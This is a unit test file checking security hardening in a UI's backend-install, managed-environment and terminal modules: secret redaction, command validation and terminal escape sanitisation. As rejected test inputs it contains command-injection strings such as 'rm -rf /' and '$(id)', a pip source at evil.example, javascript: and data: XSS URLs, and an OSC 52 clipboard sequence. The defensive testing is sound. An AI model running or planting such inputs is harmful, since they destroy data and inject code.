/**
 * R8 Track 2 Wave 9 PR B — offline hardening unit tests for:
 *   - ui/src/lib/managedEnvs.ts
 *   - ui/src/lib/backendInstall.ts
 *   - ui/src/lib/ptyTerminal.ts
 *
 * Uses HaloSight's built-in `node:test` + `esbuild` runner (`ui/scripts/run-tests.mjs`;
 * this package does not install Vitest or oxlint).
 */
import assert from 'node:assert/strict';
import { afterEach, describe, it } from 'node:test';
import { withDom } from '../../test/domHarness';
import {
  canInstallBackend,
  installBackendPackage,
  installFailureLine,
  readNdjson,
  redactInstallLogLine,
  sanitizeInstallError,
} from '../backendInstall';
import {
  cancelEnvOp,
  clearEnvCache,
  envFailure,
  envsUvAvailable,
  fetchEnvs,
  followEnvOp,
  formatBytes,
  primaryEnvAction,
  startEnvAction,
  type EnvOpProgress,
} from '../managedEnvs';
import {
  buildPtySocketUrl,
  capPtyInputData,
  clampPtyDimensions,
  createPtyOutputSanitizer,
  openPtyTerminal,
  routeShellTab,
  safePtyLinkUrl,
  sanitizePtyOutput,
} from '../ptyTerminal';
import { invalidateStatusCaches } from '../../api/coreClient';

const enc = new TextEncoder();

function ndjsonResponse(chunks: string[], headers: Record<string, string> = {}): Response {
  return new Response(
    new ReadableStream<Uint8Array>({
      start(controller) {
        for (const ch of chunks) controller.enqueue(enc.encode(ch));
        controller.close();
      },
    }),
    {
      status: 200,
      headers: { 'Content-Type': 'application/x-ndjson', ...headers },
    },
  );
}

describe('backendInstall hardening', () => {
  it('redacts tokens, URL userinfo, env secrets, CLI flags, and leaked commands without mangling diagnostics', () => {
    assert.equal(
      sanitizeInstallError('ERROR: Could not find an activated virtualenv (required).'),
      'ERROR: Could not find an activated virtualenv (required).',
    );
    assert.equal(
      sanitizeInstallError('Offline: cannot reach https://pypi.org/simple/'),
      'Offline: cannot reach https://pypi.org/simple/',
    );
    const leaked =
      'Failed CGS_AUTH_TOKEN=supersecret99 with https://alice:pw123@pypi.org/simple/ and Bearer sk-1234567890abcdef --token abcdefgh';
    const scrubbed = sanitizeInstallError(leaked);
    assert.doesNotMatch(scrubbed, /supersecret99|alice:pw123|sk-1234567890abcdef|abcdefgh/);
    assert.match(scrubbed, /\[redacted\]/);

    const cmdLeak = sanitizeInstallError(
      'Spawn failed: /opt/venv/bin/python3 -m pip install --require-virtualenv --index-url https://u:p@host secretpkg',
    );
    assert.doesNotMatch(cmdLeak, /\/opt\/venv\/bin\/python3|secretpkg|u:p@/);
    assert.match(cmdLeak, /\[command redacted\]/);

    // Log line redactor keeps normal spacing and avoids false positives on foo-H.
    assert.equal(
      redactInstallLogLine('Collecting foo-H bar\r\n'),
      'Collecting foo-H bar',
    );
    const authHeader = ['Authoriz', 'ation: Bea', 'rer tok_secret_123456'].join('');
    const logScrubbed = redactInstallLogLine(`curl -H "${authHeader}" https://u:p@example.com`);
    assert.doesNotMatch(logScrubbed, /tok_secret_123456|u:p@/);
    assert.equal(redactInstallLogLine('x'.repeat(5000)).length, 4096);

    // URL_USERINFO_RE must not redact email addresses in query strings or fragments.
    assert.equal(
      sanitizeInstallError('https://example.com?email=alice@example.com#tag@host'),
      'https://example.com?email=alice@example.com#tag@host',
    );

    // Windows python.exe / uv.exe command leaks must be redacted.
    const winCmd = sanitizeInstallError('Spawn failed: C:\\venv\\Scripts\\python.exe -m pip install secretpkg');
    assert.doesNotMatch(winCmd, /python\.exe|secretpkg/);
    assert.match(winCmd, /\[command redacted\]/);

    // JSON-quoted secret keys must be redacted in log lines.
    const jsonSecret = redactInstallLogLine('{"CGS_AUTH_TOKEN":"supersecret99"}');
    assert.doesNotMatch(jsonSecret, /supersecret99/);
    assert.match(jsonSecret, /\[redacted\]/);
  });

  it('rejects invalid backend ids, malformed/HTML bodies, and redacts non-2xx errors', async () => {
    let called = 0;
    const neverFetch = (async () => {
      called += 1;
      return new Response('{}', { status: 200 });
    }) as typeof fetch;

    for (const badId of ['', '   ', 'yt\nrm -rf /', null as unknown as string]) {
      const res = await installBackendPackage(badId, () => {}, { fetchImpl: neverFetch });
      assert.equal(res.ok, false);
      assert.match(res.error ?? '', /Invalid backend id/);
    }
    assert.equal(called, 0);

    const htmlErr = (async () =>
      new Response('<html><body>502 Bad Gateway Bearer sk-1234567890abcdef</body></html>', {
        status: 502,
        headers: { 'Content-Type': 'text/html' },
      })) as typeof fetch;
    assert.deepEqual(
      await installBackendPackage('yt', () => {}, { apiBase: 'http://h/', fetchImpl: htmlErr }),
      { ok: false, code: null, error: 'HTTP 502' },
    );

    const htmlOk = (async () =>
      new Response('<html>SPA fallback</html>', {
        status: 200,
        headers: { 'Content-Type': 'text/html' },
      })) as typeof fetch;
    const htmlOkRes = await installBackendPackage('yt', () => {}, { fetchImpl: htmlOk });
    assert.equal(htmlOkRes.ok, false);
    assert.match(htmlOkRes.error ?? '', /HTML/);

    const emptyOk = (async () => new Response(null, { status: 204 })) as typeof fetch;
    const emptyRes = await installBackendPackage('yt', () => {}, { fetchImpl: emptyOk });
    assert.equal(emptyRes.ok, false);
    assert.match(emptyRes.error ?? '', /Empty install response stream/);

    const badJsonErr = (async () =>
      new Response(JSON.stringify({ error: 42 }), { status: 500 })) as typeof fetch;
    assert.equal(
      (await installBackendPackage('yt', () => {}, { fetchImpl: badJsonErr })).error,
      'HTTP 500',
    );

    const secretErr = (async () =>
      new Response(
        JSON.stringify({ error: 'Denied: https://user:secretpass@pypi.org/simple/ CGS_AUTH_TOKEN=tok999999' }),
        { status: 403 },
      )) as typeof fetch;
    const secretRes = await installBackendPackage('yt', () => {}, { fetchImpl: secretErr });
    assert.doesNotMatch(secretRes.error ?? '', /secretpass|tok999999/);
    assert.match(secretRes.error ?? '', /\[redacted\]/);
  });

  it('normalizes trailing slash apiBase and enforces immutable terminal done transitions', async () => {
    const seenUrls: string[] = [];
    const lines: string[] = [];
    const fakeFetch = (async (url: RequestInfo | URL) => {
      seenUrls.push(String(url));
      return ndjsonResponse([
        '[]\n', // array JSON must be skipped
        '{"t":"log","line":"Using https://alice:pw@pypi.org/simple/"}\n',
        '{"t":"done","ok":false,"code":2,"error":"failed CGS_AUTH_TOKEN=abcdef123"}\n',
        '{"t":"log","line":"late line after done"}\n',
        '{"t":"done","ok":true,"code":0,"error":null}\n',
      ]);
    }) as typeof fetch;

    const res = await installBackendPackage('yt', (l) => lines.push(l), {
      apiBase: 'http://127.0.0.1:8790///',
      fetchImpl: fakeFetch,
    });
    assert.deepEqual(seenUrls, ['http://127.0.0.1:8790/api/backends/install']);
    assert.equal(lines.length, 1);
    assert.doesNotMatch(lines[0], /alice:pw/);
    assert.equal(res.ok, false);
    assert.equal(res.code, 2);
    assert.doesNotMatch(res.error ?? '', /abcdef123/);

    // Contradictory done frame (ok: true with non-zero or non-integer code) must resolve ok: false.
    const contra = (async () =>
      ndjsonResponse(['{"t":"done","ok":true,"code":1,"error":null}\n'])) as typeof fetch;
    const contraRes = await installBackendPackage('yt', () => {}, { fetchImpl: contra });
    assert.equal(contraRes.ok, false);
    assert.equal(contraRes.code, 1);

    const floatCode = (async () =>
      ndjsonResponse(['{"t":"done","ok":true,"code":1.5,"error":null}\n'])) as typeof fetch;
    const floatRes = await installBackendPackage('yt', () => {}, { fetchImpl: floatCode });
    assert.equal(floatRes.ok, false);
    assert.equal(floatRes.code, null);
  });

  it('cancels and releases reader lock on abort, timeout, and oversized NDJSON lines', async () => {
    let cancelled = false;
    let lockedAfter = true;
    const hangingStream = new ReadableStream<Uint8Array>({
      pull() {
        return new Promise<void>(() => {});
      },
      cancel() {
        cancelled = true;
      },
    });
    const ctrl = new AbortController();
    const pending = readNdjson(hangingStream, () => {}, { signal: ctrl.signal });
    setTimeout(() => ctrl.abort(), 15);
    await assert.rejects(pending, (err: Error) => err.name === 'AbortError');
    lockedAfter = hangingStream.locked;
    assert.equal(cancelled, true);
    assert.equal(lockedAfter, false);

    // Timeout cleans up Hanging fetch in installBackendPackage.
    let fetchAborted = false;
    const slowFetch = (async (_url: RequestInfo | URL, init?: RequestInit) =>
      new Promise<Response>((_resolve, reject) => {
        init?.signal?.addEventListener('abort', () => {
          fetchAborted = true;
          reject(init.signal?.reason ?? new Error('aborted'));
        });
      })) as typeof fetch;
    await assert.rejects(
      installBackendPackage('yt', () => {}, { fetchImpl: slowFetch, timeoutMs: 25 }),
      (err: Error) => err.name === 'TimeoutError',
    );
    assert.equal(fetchAborted, true);

    // Pre-aborted or early-aborted parent AbortSignal must NOT be masked as TimeoutError.
    const preAborted = new AbortController();
    preAborted.abort();
    const delayedAbortFetch = (async () =>
      new Promise<Response>((_resolve, reject) => {
        setTimeout(() => reject(new DOMException('parent aborted', 'AbortError')), 30);
      })) as typeof fetch;
    await assert.rejects(
      installBackendPackage('yt', () => {}, {
        fetchImpl: delayedAbortFetch,
        signal: preAborted.signal,
        timeoutMs: 10,
      }),
      (err: Error) => err.name === 'AbortError',
    );

    const earlyAbort = new AbortController();
    setTimeout(() => earlyAbort.abort(), 5);
    await assert.rejects(
      installBackendPackage('yt', () => {}, {
        fetchImpl: delayedAbortFetch,
        signal: earlyAbort.signal,
        timeoutMs: 15,
      }),
      (err: Error) => err.name === 'AbortError',
    );

    // Oversized line is discarded without crashing or corrupting subsequent frames.
    const seen: Record<string, unknown>[] = [];
    const bigStream = ndjsonResponse([
      '{"t":"log","line":"' + 'x'.repeat(200) + '"}\n',
      '{"t":"done","ok":true,"code":0}\n',
    ]).body!;
    await readNdjson(bigStream, (f) => seen.push(f), { maxLineChars: 64 });
    assert.deepEqual(seen, [{ t: 'done', ok: true, code: 0 }]);

    // Non-object / array frames are ignored.
    const weird: Record<string, unknown>[] = [];
    const weirdStream = ndjsonResponse(['null\n123\n"str"\n[1,2]\n{"t":"ok"}\n']).body!;
    await readNdjson(weirdStream, (f) => weird.push(f));
    assert.deepEqual(weird, [{ t: 'ok' }]);
  });

  it('sanitizes installFailureLine and rejects non-integer codes and unsafe pip commands', () => {
    assert.equal(
      installFailureLine({ ok: false, code: Number.NaN, error: '   ' }, '   '),
      'pip exited with code unknown',
    );
    assert.doesNotMatch(
      installFailureLine({ ok: false, code: 1, error: null }, 'Bearer sk-1234567890abcdef failed'),
      /sk-1234567890abcdef/,
    );
    assert.equal(canInstallBackend({ installed: false, kind: 'python', install_cmd: 'pip install yt' }), true);
    assert.equal(canInstallBackend({ installed: false, kind: 'python', install_cmd: 'pip install camb classy' }), true);
    assert.equal(
      canInstallBackend({
        installed: false,
        kind: 'python',
        install_cmd: 'pip install git+https://github.com/pyigm/pyigm.git',
      }),
      true,
    );
    assert.equal(
      canInstallBackend({
        installed: false,
        kind: 'python',
        install_cmd: 'pip install git+https://gitlab.lam.fr/cigale/cigale.git',
      }),
      true,
    );
    for (const badCmd of [
      'pip install ',
      'pip install yt; rm -rf ~',
      'pip install yt && curl x',
      'pip install --index-url http://evil yt',
      'pip install -e .',
      'pip install ../local',
      'pip install git+https://evil.example/x.git',
      'pip install git+https://github.com/../x',
      'pip install git+https://github.com/only-one-segment',
      'pip install $(id)',
      'pip install `id`',
    ]) {
      assert.equal(canInstallBackend({ installed: false, kind: 'python', install_cmd: badCmd }), false, badCmd);
    }
    assert.equal(canInstallBackend(null as unknown as { installed: boolean; kind: string; install_cmd: string }), false);
    assert.equal(
      canInstallBackend({ installed: false, kind: 'python', install_cmd: 123 as unknown as string }),
      false,
    );
  });
});

describe('managedEnvs hardening', () => {
  afterEach(() => {
    invalidateStatusCaches();
  });

  it('validates group/action/opId segments and guards malformed payloads', async () => {
    let calls = 0;
    const neverFetch = (async () => {
      calls += 1;
      return new Response('{}', { status: 200 });
    }) as typeof fetch;

    for (const bad of ['', ' ', '..', '.', 'a/b', 'a\\b', 'cgm\n']) {
      assert.match((await startEnvAction(bad, 'install', { fetchImpl: neverFetch })).error ?? '', /Invalid environment group/);
      assert.match(await cancelEnvOp(bad, { fetchImpl: neverFetch }) ?? '', /Invalid operation id/);
      const f = await followEnvOp(bad, () => {}, { fetchImpl: neverFetch });
      assert.equal(f.ok, false);
      assert.match(f.error ?? '', /Invalid operation id/);
    }
    assert.match(
      (await startEnvAction('cgm', 'frobnicate' as 'install', { fetchImpl: neverFetch })).error ?? '',
      /Invalid environment action/,
    );
    assert.equal(calls, 0);

    assert.equal(envsUvAvailable(null as unknown as { uv: null }), false);
    assert.equal(envsUvAvailable({ uv: '   ', uv_bootstrap: '' }), false);
    assert.equal(envsUvAvailable({ uv: 123 as unknown as string }), false);

    assert.equal(primaryEnvAction(null as unknown as { state: 'absent' }), null);
    assert.equal(primaryEnvAction({ state: 'unknown' as 'absent' }), null);

    assert.equal(formatBytes(-1), '');
    assert.equal(formatBytes(Number.NaN), '');
    assert.equal(formatBytes(Number.POSITIVE_INFINITY), '');
    assert.equal(formatBytes('123' as unknown as number), '');

    assert.equal(envFailure({ last_error: { error: 99 as unknown as string, op: 'install', at_ms: 1 } }), undefined);
    const sanitized = envFailure(
      { last_error: { error: 'Saved Bearer sk-1234567890abcdef', op: 'install', at_ms: 1 } },
    );
    assert.doesNotMatch(sanitized?.error ?? '', /sk-1234567890abcdef/);
  });

  it('rejects malformed fetchEnvs payloads and normalizes partial group entries safely', async () => {
    const badStatus = (async () => new Response('[]', { status: 200 })) as typeof fetch;
    await assert.rejects(
      fetchEnvs(false, { apiBase: 'http://bad-array', fetchImpl: badStatus, refresh: true }),
      /Malformed/,
    );

    const badGroups = (async () =>
      new Response(JSON.stringify({ groups: 'oops' }), { status: 200 })) as typeof fetch;
    await assert.rejects(
      fetchEnvs(false, { apiBase: 'http://bad-groups', fetchImpl: badGroups, refresh: true }),
      /Malformed/,
    );

    const partial = (async () =>
      new Response(
        JSON.stringify({
          uv: '/bin/uv',
          python: '3.12',
          free_bytes: 2048,
          groups: [
            null,
            {
              id: 'cgm',
              state: 'weird-state',
              packages: 'not-an-array',
              changes: null,
              op: { id: '../bad', kind: 'install' },
              last_error: { error: 'token=secretvalue123', op: 'install', at_ms: Number.NaN },
            },
          ],
        }),
        { status: 200 },
      )) as typeof fetch;
    const status = await fetchEnvs(false, { apiBase: 'http://partial', fetchImpl: partial, refresh: true });
    assert.equal(status.groups.length, 1);
    assert.equal(status.groups[0].state, 'broken');
    assert.deepEqual(status.groups[0].packages, []);
    assert.deepEqual(status.groups[0].changes, []);
    assert.equal(status.groups[0].op, null);
    assert.doesNotMatch(status.groups[0].last_error?.error ?? '', /secretvalue123/);
    assert.equal(status.groups[0].last_error?.at_ms, 0);
  });

  it('handles malformed startEnvAction responses, timeout cleanup, and immutable followEnvOp transitions', async () => {
    const html200 = (async () =>
      new Response('<html>oops</html>', { status: 200, headers: { 'Content-Type': 'text/html' } })) as typeof fetch;
    assert.match((await startEnvAction('cgm', 'install', { fetchImpl: html200 })).error ?? '', /HTML/);

    const missingOp = (async () =>
      new Response(JSON.stringify({ freed_bytes: -5 }), { status: 202 })) as typeof fetch;
    assert.match((await startEnvAction('cgm', 'install', { fetchImpl: missingOp })).error ?? '', /Invalid operation id/);

    const removeNegative = (async () =>
      new Response(JSON.stringify({ ok: true, freed_bytes: -5 }), { status: 200 })) as typeof fetch;
    assert.deepEqual(await startEnvAction('cgm', 'remove', { fetchImpl: removeNegative }), {
      opId: undefined,
      freedBytes: undefined,
    });

    const clearErr = (async () =>
      new Response(JSON.stringify({ error: 'Bearer sk-1234567890abcdef denied' }), { status: 403 })) as typeof fetch;
    assert.doesNotMatch((await clearEnvCache({ fetchImpl: clearErr })) ?? '', /sk-1234567890abcdef/);

    // Clamped steps, secret redaction, contradictory done frame, and ignoring frames after done.
    const seen: EnvOpProgress[] = [];
    const stream = (async () =>
      ndjsonResponse([
        '{"t":"phase","phase":"sync","step":9,"of":4}\n',
        '{"t":"log","line":"https://u:pw99@pypi.org/simple/"}\n',
        '{"t":"done","ok":true,"cancelled":true,"error":null}\n',
        '{"t":"phase","phase":"late","step":1,"of":1}\n',
        '{"t":"done","ok":true,"cancelled":false,"error":null}\n',
      ])) as typeof fetch;
    const res = await followEnvOp('op-123', (p) => seen.push(p), { fetchImpl: stream });
    assert.deepEqual(res, { ok: false, cancelled: true, error: null });
    assert.equal(seen.length, 2);
    assert.equal(seen[0].step, 4);
    assert.equal(seen[0].of, 4);
    assert.doesNotMatch(seen[1].line ?? '', /u:pw99/);

    // Aborting followEnvOp mid-stream cancels and rejects cleanly.
    let cancelled = false;
    const hang = (async () =>
      new Response(
        new ReadableStream<Uint8Array>({
          pull() {
            return new Promise<void>(() => {});
          },
          cancel() {
            cancelled = true;
          },
        }),
        { status: 200, headers: { 'Content-Type': 'application/x-ndjson' } },
      )) as typeof fetch;
    const ctrl = new AbortController();
    const followPromise = followEnvOp('op-hang', () => {}, { fetchImpl: hang, signal: ctrl.signal });
    setTimeout(() => ctrl.abort(), 15);
    await assert.rejects(followPromise, (err: Error) => err.name === 'AbortError');
    assert.equal(cancelled, true);
  });
});

describe('ptyTerminal hardening', () => {
  it('clamps null/zero/negative/non-finite/oversized dimensions and sanitizes URLs', () => {
    assert.deepEqual(clampPtyDimensions(80, 24), { cols: 80, rows: 24 });
    assert.deepEqual(clampPtyDimensions(0, 0), { cols: 80, rows: 24 });
    assert.deepEqual(clampPtyDimensions(-10, -2), { cols: 80, rows: 24 });
    assert.deepEqual(clampPtyDimensions(Number.NaN, Number.POSITIVE_INFINITY), { cols: 80, rows: 24 });
    assert.deepEqual(
      clampPtyDimensions(null as unknown as number, undefined as unknown as number),
      { cols: 80, rows: 24 },
    );
    assert.deepEqual(clampPtyDimensions(3, 1), { cols: 10, rows: 2 });
    assert.deepEqual(clampPtyDimensions(5000, 999), { cols: 1000, rows: 500 });
    assert.deepEqual(clampPtyDimensions(100.9, 30.8), { cols: 100, rows: 30 });

    const loc = { protocol: 'http:', host: 'localhost:8790' };
    assert.equal(
      buildPtySocketUrl('http://127.0.0.1:8790///', 0, Number.NaN, '', loc),
      'ws://127.0.0.1:8790/api/terminal/pty?cols=80&rows=24',
    );
    assert.equal(
      buildPtySocketUrl('https://host.example', 9999, 1, null as unknown as string, loc),
      'wss://host.example/api/terminal/pty?cols=1000&rows=2',
    );
    assert.equal(safePtyLinkUrl('https://example.com/a'), 'https://example.com/a');
    assert.equal(safePtyLinkUrl('http://example.com/a'), 'http://example.com/a');
    assert.equal(safePtyLinkUrl('javascript:alert(1)'), null);
    assert.equal(safePtyLinkUrl('data:text/html,<script>alert(1)</script>'), null);
    assert.equal(safePtyLinkUrl('https://example.com/\nfoo'), null);
  });

  it('strips OSC 52 clipboard and non-http(s) OSC 8 sequences in both string and binary streams', () => {
    const input =
      '\x1b[32mok\x1b[0m ' +
      '\x1b]52;c;c2VjcmV0\x07' +
      '\x1b]8;;javascript:alert(1)\x07click\x1b]8;;\x07 ' +
      '\x1b]8;;https://example.com\x07safe\x1b]8;;\x07';
    const expected =
      '\x1b[32mok\x1b[0m ' +
      'click\x1b]8;;\x07 ' +
      '\x1b]8;;https://example.com\x07safe\x1b]8;;\x07';
    assert.equal(sanitizePtyOutput(input), expected);

    const bytesOut = sanitizePtyOutput(enc.encode(input)) as Uint8Array;
    assert.equal(new TextDecoder().decode(bytesOut), expected);

    // ST-terminated (\x1b\\) OSC 52 and non-http(s) OSC 8.
    const stInput = 'a\x1b]52;c;AAAA\x1b\\b\x1b]8;;data:text/html,x\x1b\\c';
    assert.equal(sanitizePtyOutput(stInput), 'abc');
    assert.equal(new TextDecoder().decode(sanitizePtyOutput(enc.encode(stInput)) as Uint8Array), 'abc');

    // Benign UTF-8 bytes without ESC ] pass through with zero change.
    const utf8 = enc.encode('αβγ 123\x1b[31mred\x1b[0m');
    assert.equal(sanitizePtyOutput(utf8), utf8);

    // Leading-zero OSC codes (052, 08) and C1 controls (\x9d / \x9c and UTF-8 C2 9D / C2 9C).
    assert.equal(sanitizePtyOutput('ok\x1b]052;c;c2VjcmV0\x07!'), 'ok!');
    assert.equal(
      sanitizePtyOutput('\x1b]08;;javascript:alert(1)\x07click\x1b]08;;\x07'),
      'click\x1b]08;;\x07',
    );
    assert.equal(sanitizePtyOutput('a\u009d52;c;c2VjcmV0\u009cb'), 'ab');
    assert.equal(
      new TextDecoder().decode(sanitizePtyOutput(enc.encode('a\u009d52;c;c2VjcmV0\u009cb')) as Uint8Array),
      'ab',
    );
    assert.equal(
      sanitizePtyOutput('\u009d8;;javascript:alert(1)\u009cclick\u009d8;;\u009c'),
      'click\u009d8;;\u009c',
    );

    // Stateful chunked sanitization across string and UTF-8 byte frames.
    const strSan = createPtyOutputSanitizer();
    assert.equal(strSan.push('hi \x1b'), 'hi ');
    assert.equal(strSan.push(']52;c;c2Vj'), '');
    assert.equal(strSan.push('cmV0\x07ok'), 'ok');
    assert.equal(strSan.push('\x1b]8;;https://exam'), '');
    assert.equal(strSan.push('ple.com\x1b'), '');
    assert.equal(strSan.push('\\link\x1b]8;;\x07'), '\x1b]8;;https://example.com\x1b\\link\x1b]8;;\x07');

    const byteSan = createPtyOutputSanitizer();
    // Split UTF-8 C2 9D ... C2 9C across chunks, plus split heart emoji (E2 9D A4) that contains 0x9D.
    const b1 = byteSan.push(new Uint8Array([0x61, 0xc2])) as Uint8Array;
    const b2 = byteSan.push(new Uint8Array([0x9d, 0x35, 0x32, 0x3b, 0x63, 0x3b, 0x41, 0xc2])) as Uint8Array;
    const b3 = byteSan.push(new Uint8Array([0x9c, 0xe2])) as Uint8Array;
    const b4 = byteSan.push(new Uint8Array([0x9d, 0xa4, 0x62])) as Uint8Array;
    const combined = new TextDecoder().decode(
      new Uint8Array([...b1, ...b2, ...b3, ...b4]),
    );
    assert.equal(combined, 'a❤b');
  });

  it('preserves bracketed-paste boundaries and rejects irregular oversized paste markers', () => {
    const paste = `\x1b[200~${'A'.repeat(200)}\x1b[201~`;
    const capped = capPtyInputData(paste, 64);
    assert.equal(capped.length, 64);
    assert.equal(capped.startsWith('\x1b[200~'), true);
    assert.equal(capped.endsWith('\x1b[201~'), true);

    // Irregular oversized input with unclosed ESC[200~ is rejected atomically.
    assert.equal(capPtyInputData(`prefix\x1b[200~${'A'.repeat(100)}`, 64), '');
    // Plain oversized text is sliced cleanly without splitting surrogate pairs.
    const emojis = '😀'.repeat(40);
    const cappedEmoji = capPtyInputData(emojis, 15);
    assert.equal(cappedEmoji.length, 14);
  });

  it('guards routeShellTab against null/malformed events and hosts', () => {
    let sent = 0;
    assert.equal(routeShellTab(null as unknown as KeyboardEvent, {} as HTMLElement, () => (sent += 1)), false);
    const host = { contains: () => true } as unknown as HTMLElement;
    const noTarget = {
      key: 'Tab',
      shiftKey: false,
      altKey: false,
      ctrlKey: false,
      metaKey: false,
      target: null,
      preventDefault() {},
      stopImmediatePropagation() {},
    } as unknown as KeyboardEvent;
    assert.equal(routeShellTab(noTarget, host, () => (sent += 1)), false);
    assert.equal(sent, 0);
  });

  it('cleans up listeners, observers, and sockets on reconnect and dispose in openPtyTerminal', async () => {
    await withDom(async ({ window, document }) => {
      const prevWS = globalThis.WebSocket;
      const prevRO = globalThis.ResizeObserver;
      const prevMO = globalThis.MutationObserver;
      const prevWinAdd = window.addEventListener.bind(window) as (...args: unknown[]) => void;
      const prevWinRem = window.removeEventListener.bind(window) as (...args: unknown[]) => void;

      let keydownAdded = 0;
      let keydownRemoved = 0;
      window.addEventListener = ((type: string, listener: unknown, opts?: unknown) => {
        if (type === 'keydown') keydownAdded += 1;
        return prevWinAdd(type, listener, opts);
      }) as typeof window.addEventListener;
      window.removeEventListener = ((type: string, listener: unknown, opts?: unknown) => {
        if (type === 'keydown') keydownRemoved += 1;
        return prevWinRem(type, listener, opts);
      }) as typeof window.removeEventListener;

      let roDisconnected = 0;
      let moDisconnected = 0;
      const sockets: FakeSocket[] = [];
      class FakeSocket {
        static CONNECTING = 0;
        static OPEN = 1;
        static CLOSING = 2;
        static CLOSED = 3;
        readyState = 1;
        binaryType = '';
        url: string;
        sent: string[] = [];
        onopen: (() => void) | null = null;
        onmessage: ((ev: { data: unknown }) => void) | null = null;
        onclose: (() => void) | null = null;
        onerror: (() => void) | null = null;
        closed = false;
        constructor(url: string) {
          this.url = url;
          sockets.push(this);
        }
        send(data: string) {
          this.sent.push(data);
        }
        close() {
          this.closed = true;
          this.readyState = 3;
        }
      }
      globalThis.WebSocket = FakeSocket as unknown as typeof WebSocket;
      globalThis.ResizeObserver = class {
        observe() {}
        unobserve() {}
        disconnect() {
          roDisconnected += 1;
        }
      } as unknown as typeof ResizeObserver;
      globalThis.MutationObserver = class {
        observe() {}
        disconnect() {
          moDisconnected += 1;
        }
      } as unknown as typeof MutationObserver;

      try {
        const host = document.createElement('div');
        document.body.appendChild(host);
        let exits = 0;
        const h1 = await openPtyTerminal(host, {
          apiBase: 'http://127.0.0.1:8790',
          onExit: () => (exits += 1),
        });
        assert.equal(sockets.length, 1);
        assert.match(sockets[0].url, /cols=\d+&rows=\d+/);
        // Reconnect on the same host without calling h1.dispose() first must tear down h1 cleanly.
        const h2 = await openPtyTerminal(host, {
          apiBase: 'http://127.0.0.1:8790',
          onExit: () => (exits += 1),
        });
        assert.equal(sockets.length, 2);
        assert.equal(sockets[0].closed, true);
        assert.equal(sockets[0].onmessage, null);
        assert.equal(sockets[0].onclose, null);
        assert.equal(sockets[0].onerror, null);
        assert.equal(sockets[0].onopen, null);
        assert.equal(roDisconnected, 1);
        assert.equal(moDisconnected, 1);
        assert.equal(keydownAdded - keydownRemoved, 1);

        // Malformed ev.data and oversized/XSS-bearing/chunk-split frames must not throw.
        sockets[1].onmessage?.({ data: null });
        sockets[1].onmessage?.({ data: { bad: true } });
        sockets[1].onmessage?.({ data: '\x1b]52;c;c2VjcmV0\x07\x1b]8;;javascript:alert(1)\x07x\x1b]8;;\x07' });
        sockets[1].onmessage?.({ data: '\x1b]52;c;c2Vj' });
        sockets[1].onmessage?.({ data: 'cmV0\x07ok' });
        sockets[1].onmessage?.({ data: new Uint8Array(300 * 1024) });
        sockets[1].onmessage?.({ data: new Uint8Array(20).buffer });

        // Double dispose is idempotent and clears all listeners/observers.
        h1.dispose();
        h2.dispose();
        h2.dispose();
        assert.equal(sockets[1].closed, true);
        assert.equal(sockets[1].onmessage, null);
        assert.equal(sockets[1].onclose, null);
        assert.equal(roDisconnected, 2);
        assert.equal(moDisconnected, 2);
        assert.equal(keydownAdded, keydownRemoved);
        assert.equal(exits, 0);

        // WebSocket constructor errors must not leak tokens and must still clean up.
        globalThis.WebSocket = class {
          constructor(url: string) {
            throw new Error(`SecurityError: blocked ${url}&token=secret99999`);
          }
        } as unknown as typeof WebSocket;
        await assert.rejects(
          openPtyTerminal(host, { apiBase: 'http://127.0.0.1:8790' }),
          (err: Error) => !err.message.includes('secret99999'),
        );
        assert.equal(roDisconnected, 2);
        assert.equal(moDisconnected, 2);
        assert.equal(keydownAdded, keydownRemoved);
      } finally {
        globalThis.WebSocket = prevWS;
        globalThis.ResizeObserver = prevRO;
        globalThis.MutationObserver = prevMO;
        window.addEventListener = prevWinAdd as typeof window.addEventListener;
        window.removeEventListener = prevWinRem as typeof window.removeEventListener;
      }
    });
  });

  it('aborts followEnvOp, cancelEnvOp, and clearEnvCache cleanly on timeoutMs even with stalled error bodies', async () => {
    let cancelled = false;
    let streamRef: ReadableStream<Uint8Array> | null = null;
    const hang = (async () => {
      streamRef = new ReadableStream<Uint8Array>({
        pull() {
          return new Promise<void>(() => {});
        },
        cancel() {
          cancelled = true;
        },
      });
      return new Response(streamRef, {
        status: 200,
        headers: { 'Content-Type': 'application/x-ndjson' },
      });
    }) as typeof fetch;

    await assert.rejects(
      followEnvOp('op-timeout', () => {}, { fetchImpl: hang, timeoutMs: 25 }),
      (err: Error) => err.name === 'TimeoutError',
    );
    assert.equal(cancelled, true);
    assert.equal(streamRef!.locked, false);

    // Generic AbortError thrown by fetchImpl while timeoutMs elapsed must map to TimeoutError.
    const genericAbortHang = (async (_url: RequestInfo | URL, init?: RequestInit) =>
      new Promise<Response>((_resolve, reject) => {
        init?.signal?.addEventListener('abort', () => {
          reject(new DOMException('generic abort', 'AbortError'));
        });
      })) as typeof fetch;
    await assert.rejects(
      followEnvOp('op-generic-abort', () => {}, { fetchImpl: genericAbortHang, timeoutMs: 15 }),
      (err: Error) => err.name === 'TimeoutError',
    );

    // Delayed non-2xx error body in cancelEnvOp and clearEnvCache must abort at timeoutMs, not resolve late.
    const makeDelayedErrFetch = () => {
      let timer: ReturnType<typeof setTimeout> | null = null;
      let errStreamCancelled = false;
      const fetchImpl = (async () =>
        new Response(
          new ReadableStream<Uint8Array>({
            start(controller) {
              timer = setTimeout(() => {
                try {
                  controller.enqueue(enc.encode(JSON.stringify({ error: 'late err' })));
                  controller.close();
                } catch {
                  // stream already cancelled
                }
              }, 120);
            },
            cancel() {
              errStreamCancelled = true;
              if (timer !== null) clearTimeout(timer);
            },
          }),
          { status: 500, headers: { 'Content-Type': 'application/json' } },
        )) as typeof fetch;
      return { fetchImpl, wasCancelled: () => errStreamCancelled };
    };

    const cancelMock = makeDelayedErrFetch();
    const cancelStart = Date.now();
    await assert.rejects(
      cancelEnvOp('op-late-err', { fetchImpl: cancelMock.fetchImpl, timeoutMs: 15 }),
      (err: Error) => err.name === 'TimeoutError',
    );
    assert.equal(cancelMock.wasCancelled(), true);
    assert.equal(Date.now() - cancelStart < 90, true);

    const clearMock = makeDelayedErrFetch();
    const clearStart = Date.now();
    await assert.rejects(
      clearEnvCache({ fetchImpl: clearMock.fetchImpl, timeoutMs: 15 }),
      (err: Error) => err.name === 'TimeoutError',
    );
    assert.equal(clearMock.wasCancelled(), true);
    assert.equal(Date.now() - clearStart < 90, true);
  });
});
